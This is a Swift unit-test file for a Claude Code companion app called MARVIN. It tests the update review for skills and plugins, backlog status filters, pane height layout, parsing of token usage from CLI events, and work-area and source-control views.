        for s in [LibraryRow.State.skipped, .held, .current, .unchecked, .yours, .linked] {
            runner.expect(LibraryRow(id: "a", name: "a", state: s).update, equals: LibraryUpdate.none, "\(s) shows no update")
        }
    }

    runner.test("a version is written out") {
        var utc = Calendar(identifier: .gregorian); utc.timeZone = TimeZone(identifier: "UTC")!
        runner.expect(LibraryVersion(version: "1.4.0", commit: "3f2a91c0ffee", date: "2026-10-02T12:00:00Z").long(calendar: utc),
                      equals: "1.4.0, commit 3f2a91c, 2 Oct 2026", "all three")
        runner.expect(LibraryVersion(commit: "3f2a91c0ffee").long(calendar: utc), equals: "commit 3f2a91c", "the commit once")
        runner.expect(LibraryVersion(version: "unknown").long(calendar: utc) == nil, "nothing known says nothing")
    }

    runner.test("Update All leaves out what deserves a look, and names it") {
        let rows = state.map { [$0.row("skill:notes"), $0.row("plugin:kit@market")].compactMap { $0 } } ?? []
        runner.expect(LibraryBulk.going(rows).map(\.name), equals: ["kit"], "one goes")
        var run = LibraryBulk(rows)
        run.record("kit", status: "updated")
        runner.expect(run.outcome(one: "plugin").headline, equals: "Updated 1 plugin.", "headline")
        runner.expect(run.outcome(one: "plugin").detail, equals: "Left for you to look at: notes.", "named")
        run.record("late", status: "left-out")
        run.record("bad", status: "failed")
        runner.expect(run.outcome(one: "plugin").detail, equals: "Could not be updated: bad. Left for you to look at: notes, late.", "a failure does not hide the rest")
        runner.expect(run.isClean, equals: false, "so the notice stays")
        var review = LibraryBulk([])
        review.record("notes", status: "moved")
        runner.expect(review.outcome(one: "skill").detail, equals: "Changed since you looked, so not installed: notes.", "the review says why it left one out")
        runner.expect(review.isClean, equals: false, "and that notice stays too")
    }

    // The review: one sheet for all that waits (ADR-0154).
    func point(_ kind: String, _ path: String = "", _ detail: String = "added", site: String? = nil, count: Int? = nil, known: Bool? = nil) -> LibraryPoint {
        LibraryPoint(kind: kind, path: path, detail: detail, site: site, count: count, known: known)
    }
    func waits(_ name: String, _ points: [LibraryPoint] = [], local: LibraryRow.Local = .clean, tree: String = "t") -> LibraryRow {
        var kinds: [String] = []
        for p in points where !kinds.contains(p.kind) { kinds.append(p.kind) }
        return LibraryRow(id: "skill:\(name)", name: name, state: .update, tree: tree, attention: kinds, points: points, local: local)
    }
    let plainRow = waits("plain")
    let linked = waits("linked", [point("address", "SKILL.md", "docs.example", site: "docs.example", count: 1, known: false)])
    let scripted = waits("scripted", [point("script", "run.sh"), point("address", "SKILL.md", "a.dev", site: "a.dev", count: 1, known: false)])
    let mine = waits("mine", local: .changed)
    let unsure = waits("unsure", local: .unknown)
    let all = [plainRow, linked, scripted, mine, unsure]

    runner.test("the button leads somewhere: a review when something needs a look, else Update All") {
        runner.expect(LibraryReview.button(all, filtering: false).title, equals: "Review 5\u{2026}", "a review")
        runner.expect(LibraryReview.button(all, filtering: false).reviews, equals: true, "which opens the sheet")
        runner.expect(LibraryReview.button([plainRow], filtering: false).title, equals: "Update All", "nothing to look at")
        runner.expect(LibraryReview.button([plainRow, waits("b")], filtering: true).title, equals: "Update These 2", "only what the filter shows")
        runner.expect(LibraryReview.button([plainRow], filtering: false).reviews, equals: false, "no sheet")
        runner.expect(LibraryReview.why([plainRow]) == nil, "nothing to explain")
        runner.expect(LibraryReview.why(all), equals: "4 of these 5 bring new links, scripts or settings, or you changed your copy. So you review them before anything is installed.", "one sentence")
        runner.expect(LibraryReview.why([scripted, plainRow])?.hasPrefix("1 of these 2 brings new") == true, "of one")
        runner.expect(LibraryReview.why([scripted])?.hasPrefix("It brings new links, scripts or settings, or you changed your copy. So you review it") == true, "the only one")
    }

    runner.test("three groups, and only text and links are ticked at the start") {
        let groups = LibraryReview.groups(all)
        runner.expect(groups.map(\.group), equals: [.text, .runs, .mine], "in this order")
        runner.expect(groups.map { $0.rows.map(\.name) }, equals: [["plain", "linked"], ["scripted"], ["mine", "unsure"]], "each row once")
        runner.expect(LibraryReview.groups([scripted]).map(\.group), equals: [.runs], "no empty group")
        for kind in ["script", "program", "mcp", "hook", "command", "agent", "tools", "settings", "link", "hidden", "long", "a word of tomorrow"] {
            runner.expect(LibraryReview.group(of: waits("x", [point(kind)])), equals: .runs, "\(kind) is not only text")
        }
        let ticks = LibraryTicks(all)
        runner.expect(ticks.going(all).map(\.name), equals: ["plain", "linked"], "ticked at the start")
    }

    runner.test("a tick is for what was on screen") {
        var ticks = LibraryTicks(all)
        ticks.set(.runs, all, to: true)
        runner.expect(ticks.going(all).map(\.name), equals: ["plain", "linked", "scripted"], "a group's own tick")
        ticks.set(.mine, all, to: true)
        runner.expect(ticks.isOn(mine), equals: false, "a group never decides about the user's own changes")
        ticks.set(mine, to: true)
        runner.expect(ticks.isOn(mine), equals: true, "the row itself does")
        ticks.set(.text, all, to: false)
        runner.expect(ticks.going(all).map(\.name), equals: ["scripted", "mine"], "and off again")
        runner.expect(ticks.isOn(waits("scripted", scripted.points, tree: "newer")), equals: false, "another version was not seen")
        runner.expect(ticks.isOn(waits("scripted", scripted.points + [point("hook")])), equals: false, "nor another reason to look")
        runner.expect(ticks.isOn(waits("scripted", scripted.points, local: .changed)), equals: false, "nor a copy changed since")
        runner.expect(LibraryTicks([]).going(all).isEmpty, "what comes in later is not ticked")
        runner.expect(LibraryTicks([LibraryRow(id: "a", name: "a", state: .update)]).going([LibraryRow(id: "a", name: "a", state: .update)]).isEmpty, "a version without a digest cannot go")
    }

    runner.test("what is new, in plain words") {
        func say(_ points: [LibraryPoint]) -> [String] { LibraryReview.words(waits("x", points)) }
        runner.expect(say([]), equals: ["Only its text changed"], "nothing to look at")
        runner.expect(LibraryReview.words(linked), equals: ["1 new link: docs.example"], "one link")
        runner.expect(say([point("address", site: "a.dev", count: 2, known: false), point("address", site: "b.dev", count: 1, known: false),
                           point("address", site: "code.dev", count: 3, known: true)]),
                      equals: ["3 new links to 2 sites: a.dev, b.dev", "3 more links to code.dev, which your version names too"], "by site")
        runner.expect(say((1...5).map { point("address", site: "\($0).dev", count: 1, known: false) }), equals: ["5 new links to 5 sites: 1.dev, 2.dev, 3.dev and 2 more"], "not a wall of names")
        runner.expect(say([point("script", "a.sh", "changed"), point("script", "b.sh", "changed"), point("script", "c.sh", "changed"), point("script", "d.py")]),
                      equals: ["1 new script", "3 changed scripts"], "scripts")
        let hidden = (0..<9).map { point("hidden", $0 < 7 ? "scripts/tests/\($0).py" : "\($0).md", "characters that cannot be seen") }
        runner.expect(say(hidden), equals: ["Hidden characters in 9 files, 7 of them tests"], "hidden characters")
        runner.expect(say([point("hidden", "a.test.js")]), equals: ["Hidden characters in 1 file, a test"], "one test")
        runner.expect(say([point("hidden", "latest.md")]), equals: ["Hidden characters in 1 file"], "not a test")
        runner.expect(say([point("tools", "SKILL.md", "allowed-tools: Bash")]), equals: ["It allows itself more: allowed-tools: Bash"], "tools")
        runner.expect(say([point("mcp", ".mcp.json"), point("hook", "hooks/a"), point("settings", "bin/x")]),
                      equals: ["New or changed hooks", "New or changed MCP servers", "New or changed settings"], "what a plugin brings")
        runner.expect(say([point("a word of tomorrow", "x", "y")]), equals: ["a word of tomorrow: y"], "an unknown reason is not hidden")
        let old = LibraryRow(id: "a", name: "a", state: .update, tree: "t", attention: ["script", "address"])
        runner.expect(LibraryReview.words(old), equals: ["Scripts, new addresses"], "found by an engine that did not say more")
        runner.expect(LibraryReview.lacksWords([old]), equals: true, "so the sheet asks again")
        runner.expect(LibraryReview.lacksWords(all), equals: false, "here it need not")
        runner.expect(point("address", "SKILL.md", "code.dev/new", site: "code.dev", count: 2, known: true).line,
                      equals: "SKILL.md: code.dev/new (your version names code.dev too)", "the whole address in the detail")
    }

    runner.test("only what the sheet showed is installed") {
        func fetched(tree: String = "t", local: String = "clean", kinds: [String] = []) -> LibraryPreview? {
            let points = kinds.map { #"{"kind":"\#($0)","path":"p","detail":"d"}"# }.joined(separator: ",")
            let json = #"{"id":"skill:x","name":"x","source":"s","from":{},"to":{},"tree":"\#(tree)","base":"b","local":"\#(local)","files":[],"texts":[],"attention":[\#(points)]}"#
            return try? JSONDecoder().decode(LibraryPreview.self, from: Data(json.utf8))
        }
        runner.expect(fetched().map { LibraryReview.mayGo(plainRow, $0) }, equals: true, "as shown")
        runner.expect(fetched(tree: "u").map { LibraryReview.mayGo(plainRow, $0) }, equals: false, "another version")
        runner.expect(fetched(local: "changed").map { LibraryReview.mayGo(plainRow, $0) }, equals: false, "changed here since")
        runner.expect(fetched(local: "changed").map { LibraryReview.mayGo(mine, $0) }, equals: true, "that was shown and answered")
        runner.expect(fetched(kinds: ["long"]).map { LibraryReview.mayGo(plainRow, $0) }, equals: false, "a reason to look that was not on screen")
        runner.expect(fetched(kinds: ["script"]).map { LibraryReview.mayGo(scripted, $0) }, equals: true, "one that was")
    }

    runner.test("a source that has it no more: said once, and two ways out") {
        let gone = LibraryRow(id: "skill:a", name: "a", state: .gone, reason: "The folder is not there any more.", source: .init(label: "s"))
        runner.expect(gone.update, equals: .gone("The folder is not there any more."), "not the same as no answer")
        let entry = LibraryEntry(id: "a", name: "a", summary: "", place: .installed(on: true), update: gone.update)
        let shown = LibraryPlan.sections(.updates, [entry])
        runner.expect(shown.map(\.title), equals: ["Gone from its source"], "its own group")
        runner.expect(shown.first?.startsCollapsed, equals: false, "open, until the user decides")
        runner.expect(gone.goneNote, equals: "Its source no longer has it, so there will be no updates. Your copy on this Mac keeps working.", "and what it means")
        runner.expect(gone.standing, equals: "The folder is not there any more.", "with the reason beside it")
        let held = LibraryRow(id: "skill:a", name: "a", state: .held, reason: "The folder is not there any more.", source: .init(label: "s"), hold: true)
        runner.expect(held.standing, equals: "MARVIN stopped asking. The folder is not there any more.", "after Stop Asking")
        runner.expect(held.goneNote == nil && LibraryPlan.sections(.updates, [LibraryEntry(id: "a", name: "a", summary: "", place: .installed(on: true), update: held.update)]).isEmpty, "and out of the list")
        runner.expect(LibraryRemoval.of(gone).text, equals: "Its folder goes to the Trash, where you can take it back. Claude Code uses the same folder, so it loses the skill too.", "a skill")
        let plugin = LibraryRow(id: "plugin:a@m", kind: "plugin", name: "a", state: .gone)
        runner.expect(LibraryRemoval.of(plugin).text.contains("the list that MARVIN and Claude Code share"), "a plugin")
        runner.expect(LibraryRemoval.of(plugin).text.contains("cannot be installed again from there"), "and what that means")
        let own = LibraryRow(id: "project:a", name: "a", state: .gone)
        runner.expect(LibraryRemoval.of(own).text.contains("part of this project"), "a project's own skill")
    }

    runner.test("the sheet asks about the copy here only when it may hold the user's changes") {
        func preview(_ local: String) -> LibraryPreview? {
            let json = #"{"id":"skill:n","name":"n","source":"s","from":{},"to":{"version":"2"},"tree":"b","base":"a","local":"\#(local)","files":[{"path":"SKILL.md","change":"changed"},{"path":"x.sh","change":"added"}],"texts":[],"attention":[{"kind":"script","path":"x.sh","detail":"added"},{"kind":"tools","path":"SKILL.md","detail":"Bash"},{"kind":"script","path":"y.sh","detail":"added"}]}"#
            return try? JSONDecoder().decode(LibraryPreview.self, from: Data(json.utf8))
        }
        runner.expect(preview("clean")?.question == nil && preview("clean") != nil, "as it was fetched")
        runner.expect(preview("changed")?.question?.hasPrefix("You changed") == true, "changed here")
        runner.expect(preview("unknown")?.question?.contains("cannot tell") == true, "not known is said")
        runner.expect(preview("new word")?.question?.contains("cannot tell") == true, "nor is an unknown word clean")
        runner.expect(preview("clean")?.filesLine, equals: "2 files: 1 new, 1 changed", "files")
        runner.expect(preview("clean")?.groups.map(\.kind), equals: ["script", "tools"], "one heading per kind")
        runner.expect(preview("clean")?.groups.first?.points.count, equals: 2, "with its points")
    }

    runner.test("what MARVIN does not load from a plugin") {
        let some = PluginLeftOut(["bin", "hooks", "language servers"])
        runner.expect(some.parts ?? "", equals: "bin, language servers", "the hooks have a line of their own")
        runner.expect(some.whole == nil, "the rest of it is loaded")
        let none = PluginLeftOut(["the whole plugin: its manifest leaves the folder"])
        runner.expect(none.whole, equals: LibraryIssue(blocked: true, reason: "Its manifest leaves the folder"), "a refused one is marked as not loaded in the list")
        runner.expect(PluginLeftOut(nil) == PluginLeftOut([]) && PluginLeftOut(nil).parts == nil, "an engine that says nothing")
    }

    runner.test("guard: what changes the library goes out with the app's key") {
        for (file, route) in [("SkillsPane.swift", "api/skills/add"), ("PluginsPane.swift", "api/plugins/install")] {
            let parts = (paneStdSources[file] ?? "").components(separatedBy: "\"\(route)\"").dropFirst()
            runner.expect(!parts.isEmpty, "\(file) installs")
            for part in parts { runner.expect(part.prefix(1200).contains("UserKey.send(req"), "\(file): \(route) is signed") }
        }
    }
}

// MARK: - Backlog status filter (owner 25.11: "i can't filter by in progress, or blocked")
//
// The window filtered by importance and kind only. The status filter sits INSIDE the
// three-way switch (Open / To review / Resolved): each facet belongs to one scope, the
// menu offers the current scope's, and a facet picked in another scope waits there.

runner.suite("backlog status filter") {
    func item(_ id: String, status: String = "open", severity: String = "med", kind: String? = nil,
              blocked: Bool? = nil, blockedOn: String? = nil, title: String = "t") -> BacklogItem {
        BacklogItem(id: id, title: title, body: "", status: status, severity: severity, created: "2026-11-20",
                    kind: kind, blocked: blocked, blockedOn: blockedOn,
                    claimedBy: status == "doing" ? "1a2b3c4daaaa" : nil, claimedBranch: status == "doing" ? "marvin/tab/fix" : nil)
    }
    let items = [
        item("todo1", severity: "high"),
        item("todo2", severity: "low", kind: "docs", title: "Document it"),
        item("wait", severity: "high", blocked: true, blockedOn: "the lawyer"),
        item("run1", status: "doing"),
        item("run2", status: "doing", severity: "high", blocked: true, blockedOn: "a review"),
        item("cap", status: "provisional"),
        item("fin", status: "done"),
        item("gone", status: "dismissed"),
    ]
    func ids(_ f: BacklogFilter) -> [String] { BacklogBrowse.filter(items, f).map(\.id) }

    runner.test("each facet belongs to one scope, in the owner's words") {
        runner.expect(BacklogStatusFacet.facets(in: .open).map(\.title), equals: ["In progress", "Blocked", "Open, not started"], "Open")
        runner.expect(BacklogStatusFacet.facets(in: .resolved).map(\.title), equals: ["Done", "Dismissed"], "Resolved")
        runner.expect(BacklogStatusFacet.facets(in: .review).isEmpty, "To review is already the whole scope: nothing to narrow")
        runner.expect(BacklogStatusFacet.toReview.title, equals: "To review", "the facet exists for the grouping and the chips")
    }

    runner.test("In progress and Blocked are filters within Open, joined by OR") {
        runner.expect(ids(BacklogFilter(scope: .open, statuses: [.inProgress])), equals: ["run1", "run2"], "In progress is status doing")
        runner.expect(ids(BacklogFilter(scope: .open, statuses: [.blocked])), equals: ["wait", "run2"], "Blocked is the flag, whatever the status")
        runner.expect(ids(BacklogFilter(scope: .open, statuses: [.inProgress, .blocked])), equals: ["wait", "run1", "run2"], "either")
        runner.expect(ids(BacklogFilter(scope: .open, statuses: [.notStarted])), equals: ["todo1", "todo2"], "open and not blocked: what can be picked up")
        runner.expect(ids(BacklogFilter(scope: .open)), equals: ["todo1", "todo2", "wait", "run1", "run2"], "no facet, no narrowing")
    }

    runner.test("Resolved splits into Done and Dismissed") {
        runner.expect(ids(BacklogFilter(scope: .resolved, statuses: [.done])), equals: ["fin"], "done")
        runner.expect(ids(BacklogFilter(scope: .resolved, statuses: [.dismissed])), equals: ["gone"], "dismissed")
        runner.expect(ids(BacklogFilter(scope: .resolved, statuses: [.done, .dismissed])), equals: ["fin", "gone"], "both")
    }

    runner.test("a facet picked in another scope waits there and narrows nothing here") {
        let f = BacklogFilter(scope: .open, statuses: [.done])
        runner.expect(f.activeStatuses.isEmpty, "Done is not an Open facet")
        runner.expect(ids(f), equals: ["todo1", "todo2", "wait", "run1", "run2"], "the Open list is whole")
        runner.expect(f.activeFilterCount, equals: 0, "and the filter button wears no count")
        runner.expect(!f.isNarrowed, "a list nothing narrows is not 'filtered'")
    }

    runner.test("the facets are one filter on the button, and they compose with the others") {
        runner.expect(BacklogFilter(scope: .open, statuses: [.inProgress, .blocked]).activeFilterCount, equals: 1, "one group, like severity")
        let both = BacklogFilter(scope: .open, severities: ["high"], statuses: [.inProgress, .blocked])
        runner.expect(ids(both), equals: ["wait", "run2"], "high severity AND (in progress OR blocked)")
        runner.expect(both.activeFilterCount, equals: 2, "severity and status")
        runner.expect(ids(BacklogFilter(scope: .open, query: "document", statuses: [.notStarted])), equals: ["todo2"], "search composes too")
    }

    runner.test("counts say what picking a facet would show, under the other filters") {
        let open = BacklogBrowse.statusCounts(items, BacklogFilter(scope: .open))
        runner.expect(open[.inProgress], equals: 2, "in progress")
        runner.expect(open[.blocked], equals: 2, "blocked: one open, one in progress")
        runner.expect(open[.notStarted], equals: 2, "not started")
        let high = BacklogBrowse.statusCounts(items, BacklogFilter(scope: .open, severities: ["high"]))
        runner.expect(high[.notStarted], equals: 1, "the severity filter applies to the counts")
        let picked = BacklogBrowse.statusCounts(items, BacklogFilter(scope: .open, statuses: [.blocked]))
        runner.expect(picked[.inProgress], equals: 2, "the facets themselves do not shrink each other's counts")
        let resolved = BacklogBrowse.statusCounts(items, BacklogFilter(scope: .resolved))
        runner.expect(resolved[.done], equals: 1, "done")
        runner.expect(resolved[.dismissed], equals: 1, "dismissed")
    }

    runner.test("the choice is stored as text and read back, in a stable order") {
        runner.expect(BacklogStatusFacet.encode([.blocked, .inProgress, .done]), equals: "inProgress,blocked,done", "declaration order")
        runner.expect(BacklogStatusFacet.decode("blocked,inProgress"), equals: [.inProgress, .blocked], "round trip")
        runner.expect(BacklogStatusFacet.decode("blocked,retired,,"), equals: [.blocked], "an unknown word is dropped, not an error")
        runner.expect(BacklogStatusFacet.decode("").isEmpty, "empty is no filter")
    }

    runner.test("active filters are chips a person can remove, and Clear filters empties them") {
        let f = BacklogFilter(scope: .open, severities: ["high", "med"], hiddenKinds: ["docs"], statuses: [.inProgress, .blocked], onlyIds: ["wait"])
        let chips = BacklogBrowse.chips(f)
        runner.expect(chips.map(\.label), equals: ["In progress", "Blocked", "Severity: High, Medium", "Hiding Docs", "Flagged only"],
                      "the statuses first, each removable alone")
        runner.expect(BacklogBrowse.chips(BacklogFilter()).isEmpty, "no filter, no chips")
        let less = f.removing("status.blocked")
        runner.expect(less.statuses, equals: [.inProgress], "removing one chip removes one facet")
        runner.expect(f.removing("severity").severities, equals: ["high", "med", "low"], "the severity chip restores all three")
        runner.expect(f.removing("kinds").hiddenKinds.isEmpty, "the kinds chip shows them again")
        runner.expect(f.removing("flagged").onlyIds == nil, "the flagged chip drops the narrowing")
        let cleared = f.cleared()
        runner.expect(cleared.activeFilterCount, equals: 0, "Clear filters")
        runner.expect(cleared.scope, equals: .open, "the scope is the top-level view and stays")
        let searching = BacklogFilter(scope: .resolved, query: "retry", statuses: [.done]).cleared()
        runner.expect(searching.query, equals: "retry", "the search box is not a filter chip: it clears itself")
        runner.expect(searching.scope, equals: .resolved, "scope kept")
    }

    runner.test("grouping by status still bands the five statuses") {
        let sections = BacklogBrowse.sections(BacklogBrowse.filter(items, BacklogFilter(scope: .open)), group: .status)
        runner.expect(sections.map(\.title), equals: ["In progress", "Open"], "doing then open, as the group menu says")
    }
}

// MARK: - pane height band (pane-standard.md 2.12)
//
// The owner, 25.11: "the history seems to be cut if the other menu is minimised."
// A fixed 200 pt graph sat under an empty grey pane. The rule: the last open
// section that can grow fills the pane; a folded section takes only its header.

runner.suite("pane height band") {
    func section(_ id: String, chrome: Double = 28, open: Bool = true, natural: Double, minimum: Double = 80,
                 weight: Double = 1, grows: Bool = true) -> PaneBandSection {
        PaneBandSection(id: id, chrome: chrome, isOpen: open, natural: natural, minimum: minimum, weight: weight, grows: grows)
    }
    func used(_ sections: [PaneBandSection], _ h: [String: Double]) -> Double {
        sections.reduce(0) { $0 + $1.chrome + (h[$1.id] ?? 0) }
    }

    runner.test("a clean tree: History is the only open section and fills the pane") {
        let s = [section("stashes", open: false, natural: 52, grows: false), section("history", natural: 240)]
        let h = PaneBandPlan.contentHeights(available: 700, sections: s)
        runner.expect(h["stashes"], equals: 0, "a folded group takes only its header")
        runner.expect(h["history"], equals: 700 - 56, "History takes everything the headers leave, past its 240 pt of rows")
        runner.expect(used(s, h), equals: 700, "no empty space under it")
    }

    runner.test("a short list leaves the rest to History") {
        let s = [section("list", chrome: 0, natural: 130, minimum: 78, weight: 2), section("history", natural: 2880, minimum: 120)]
        let h = PaneBandPlan.contentHeights(available: 800, sections: s)
        runner.expect(h["list"], equals: 130, "five rows need no more than five rows")
        runner.expect(h["history"], equals: 800 - 28 - 130, "History gets the remainder")
    }

    runner.test("a long list scrolls and History keeps a usable share") {
        let s = [section("list", chrome: 0, natural: 2500, minimum: 78, weight: 2), section("history", natural: 2880, minimum: 120)]
        let h = PaneBandPlan.contentHeights(available: 700, sections: s)
        runner.expect((h["history"] ?? 0) >= 120, "History keeps its minimum (\(h["history"] ?? -1))")
        runner.expect((h["list"] ?? 0) > (h["history"] ?? 0), "the list, weighted 2:1, gets the larger part")
        runner.expect(used(s, h), equals: 700, "the two together fill the pane exactly")
    }

    runner.test("History folded: the list grows to the bottom") {
        let s = [section("list", chrome: 0, natural: 130, minimum: 78, weight: 2), section("history", open: false, natural: 2880, minimum: 120)]
        let h = PaneBandPlan.contentHeights(available: 800, sections: s)
        runner.expect(h["history"], equals: 0, "folded")
        runner.expect(h["list"], equals: 800 - 28, "the last open section that can grow fills")
    }

    runner.test("a section that cannot grow never takes the surplus") {
        let s = [
            section("list", chrome: 0, natural: 130, minimum: 78, weight: 2),
            section("preview", chrome: 27, natural: 60, minimum: 40, grows: false),
            section("history", open: false, natural: 100),
        ]
        let h = PaneBandPlan.contentHeights(available: 800, sections: s)
        runner.expect(h["preview"], equals: 60, "the preview of a short diff stays short")
        runner.expect(h["list"], equals: 800 - 28 - 27 - 60, "and the list, which can grow, fills")
    }

    runner.test("a cramped pane shrinks every section and never overflows") {
        let s = [section("list", chrome: 0, natural: 2500, minimum: 78, weight: 2), section("history", natural: 2880, minimum: 120)]
        let h = PaneBandPlan.contentHeights(available: 150, sections: s)
        runner.expect(used(s, h) <= 150 + 0.001, "sections plus headers fit in 150 pt (\(used(s, h)))")
        runner.expect(h.values.allSatisfy { $0 >= 0 }, "no negative height")
        let none = PaneBandPlan.contentHeights(available: 10, sections: s)
        runner.expect(none.values.allSatisfy { $0 == 0 }, "less room than the headers: nothing is drawn below them")
    }

    runner.test("property: nothing overflows, nothing is left empty while a section could grow") {
        var seed: UInt64 = 0x9E3779B97F4A7C15
        func next() -> Double {
            seed = seed &* 6364136223846793005 &+ 1442695040888963407
            return Double((seed >> 33) % 1000) / 1000
        }
        var checked = 0
        for _ in 0..<400 {
            let count = 1 + Int(next() * 4)
            var s: [PaneBandSection] = []
            for i in 0..<count {
                let natural = (next() * 3000).rounded()
                s.append(PaneBandSection(
                    id: "s\(i)", chrome: (next() * 30).rounded(), isOpen: next() > 0.35, natural: natural,
                    minimum: min(natural, (next() * 150).rounded()), weight: 1 + (next() * 2).rounded(), grows: next() > 0.3))
            }
            let available = (next() * 1400).rounded()
            let h = PaneBandPlan.contentHeights(available: available, sections: s)
            let headers = s.reduce(0) { $0 + $1.chrome }
            checked += 1
            runner.expect(h.values.allSatisfy { $0 >= 0 }, "no negative height: \(s) in \(available)")
            if available >= headers {
                runner.expect(used(s, h) <= available + 0.001, "overflow in \(available): \(s) -> \(h)")
                if s.contains(where: { $0.isOpen && $0.grows }) {
                    runner.expect(abs(used(s, h) - available) < 0.001, "empty space in \(available): \(s) -> \(h)")
                }
            }
            for sec in s where !sec.isOpen { runner.expect(h[sec.id] ?? 0, equals: 0, "folded section \(sec.id) draws no body") }
        }
        runner.expect(checked, equals: 400, "ran every case")
    }
}

// MARK: - context-tokens (ADR-0022 §2)
//
// Pin the cli.event JSON parser. The load-bearing decision is the
// EXCLUSION of `cache_creation_input_tokens` from the resident-token
// figure — those bytes are being WRITTEN to cache for the next turn,
// not bytes the model walked this turn, so summing them double-counts
// on re-cache turns.

runner.suite("context-tokens") {
    runner.test("non-assistant events return nil") {
        let json = #"{"type":"system","subtype":"init","session_id":"s1"}"#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.resident == nil, "resident should be nil")
        runner.expect(result.billable == nil, "billable should be nil")
    }

    runner.test("resident = cache_read + input") {
        let json = #"""
        {"type":"assistant","message":{"usage":{"cache_read_input_tokens":142000,"input_tokens":800,"output_tokens":1200,"cache_creation_input_tokens":5000}}}
        """#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.resident, equals: 142_800, "resident sum")
        let inner = Data(json.replacingOccurrences(of: #"{"type":"assistant","#, with: #"{"type":"assistant","parent_tool_use_id":"t1","#).utf8)
        runner.expect(ContextUsageReader.read(cliEventData: inner).resident == nil && Compaction.running(cliEventData: inner) == nil, "a subagent has a context of its own")
        let main = Data(json.replacingOccurrences(of: #"{"type":"assistant","#, with: #"{"type":"assistant","parent_tool_use_id":null,"#).utf8)
        runner.expect(ContextUsageReader.read(cliEventData: main).resident, equals: 142_800, "null is the conversation itself")
    }

    runner.test("resident must NOT include cache_creation") {
        let json = #"""
        {"type":"assistant","message":{"usage":{"cache_read_input_tokens":50000,"input_tokens":500,"cache_creation_input_tokens":100000}}}
        """#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.resident, equals: 50_500, "load-bearing exclusion")
        runner.expect(result.resident != 150_500, "resident must not be cache_creation-inclusive")
    }

    runner.test("billable = cache_creation + input") {
        let json = #"""
        {"type":"assistant","message":{"usage":{"cache_read_input_tokens":50000,"input_tokens":500,"cache_creation_input_tokens":8000}}}
        """#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.billable, equals: 8_500, "billable sum")
    }

    runner.test("missing usage returns nil") {
        let json = #"{"type":"assistant","message":{}}"#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.resident == nil, "no usage → no resident")
        runner.expect(result.billable == nil, "no usage → no billable")
    }

    runner.test("all-zero usage returns nil (no signal yet)") {
        let json = #"""
        {"type":"assistant","message":{"usage":{"cache_read_input_tokens":0,"input_tokens":0,"cache_creation_input_tokens":0}}}
        """#
        let result = ContextUsageReader.read(cliEventData: Data(json.utf8))
        runner.expect(result.resident == nil, "all-zero suppresses signal")
        runner.expect(result.billable == nil, "all-zero suppresses signal")
    }
}

// MARK: - UX review round 2, group E: window shell (W-11, R2-13, R2-17, R2-12, R2-15)

runner.suite("work-area layout (W-11)") {
    func content(file: Bool = false, preview: Bool = false, supervisor: Bool = false, bottom: Bool = false)
        -> WorkAreaLayout.Content {
        .init(hasOpenFile: file, previewOpen: preview, supervisorWorkspaceOpen: supervisor, bottomPanelOpen: bottom)
    }

    runner.test("nothing to show in the editor area: the chat fills the window") {
        runner.expect(WorkAreaLayout.mode(content()), equals: .chatFills, "no file, no preview, no workspace, no panel")
    }
    runner.test("any one surface that lives in the editor column brings the split back") {
        runner.expect(WorkAreaLayout.mode(content(file: true)), equals: .split, "a file is open")
        runner.expect(WorkAreaLayout.mode(content(preview: true)), equals: .split, "the browser preview is open")
        runner.expect(WorkAreaLayout.mode(content(supervisor: true)), equals: .split, "the Supervisor workspace is open")
        runner.expect(WorkAreaLayout.mode(content(bottom: true)), equals: .split, "terminal / problems / graph is open")
    }
    runner.test("toggling is a pure function of state: the same state always gives the same mode") {
        var seen: [WorkAreaLayout.Mode] = []
        for i in 0..<6 { seen.append(WorkAreaLayout.mode(content(file: i % 2 == 0))) }
        runner.expect(seen, equals: [.split, .chatFills, .split, .chatFills, .split, .chatFills], "alternates with the file, nothing else")
    }
    runner.test("with nothing else open the chat takes the whole work area: no capped column with empty bands beside it") {
        // Owner, 24.11.2026, on the 900 pt centred column: "if the preview is not enabled, it looks terrible".
        runner.expect(WorkAreaLayout.chatMaxWidth(.split) == nil, "the split decides the side column's width")
        runner.expect(WorkAreaLayout.chatMaxWidth(.chatFills) == nil, "the chat fills what the editor gave up")
    }
    runner.test("the tab strip band is the chat's top 33 pt (R2-13)") {
        runner.expect(WorkAreaLayout.isInTabStrip(y: 0), "top edge")
        runner.expect(WorkAreaLayout.isInTabStrip(y: 32), "last row of the strip")
        runner.expect(!WorkAreaLayout.isInTabStrip(y: 33), "the header below it is not the strip")
        runner.expect(!WorkAreaLayout.isInTabStrip(y: -1), "above the column")
    }
}

// MARK: - Source Control: two scopes, a tree for a hundred files (owner, 25.11.2026)

runner.suite("source control: which tree the pane is viewing") {
    func input(
        branch: String? = "main", tab: String? = "T54 cleanup", mode: SessionMode? = .worktree,
        present: Bool? = true, path: String? = "/Users/x/Atlas/.marvin/worktrees/tab-t54"
    ) -> SourceControlTargetInput {
        SourceControlTargetInput(
            projectRoot: "/Users/x/Atlas", projectName: "Atlas", projectBranch: branch,
            tabName: tab, tabMode: mode,
            tabTree: mode == .worktree ? SessionTreeWire(mode: .worktree, slug: "tab-t54", path: path, branch: "marvin/tab/t54") : nil,
            tabTreePresent: present, home: "/Users/x")
    }

    runner.test("no project, nothing to view") {
        let none = SourceControlTargetInput(projectRoot: nil, projectName: nil, projectBranch: nil, tabName: nil, tabMode: nil, tabTree: nil, tabTreePresent: nil, home: nil)
        runner.expect(SourceControlTarget.resolve(pin: .followTab, none) == nil, "no root, no target")
    }
    runner.test("a worktree tab: the pane views the tab's own tree and names it") {
        let t = SourceControlTarget.resolve(pin: .followTab, input())!
        runner.expect(t.kind, equals: .tab, "kind")
        runner.expect(t.path, equals: "/Users/x/Atlas/.marvin/worktrees/tab-t54", "cwd is the tab's tree")
        runner.expect(t.scopeTitle, equals: "This tab", "scope title")
        runner.expect(t.segmentTitle, equals: "This tab", "segment")
        runner.expect(t.viewingLine, equals: "Viewing: T54 cleanup · marvin/tab/t54 · .marvin/worktrees/tab-t54", "the line the owner asked for")
        runner.expect(t.actionPhrase, equals: "in tab T54 cleanup (marvin/tab/t54)", "what a confirmation says")
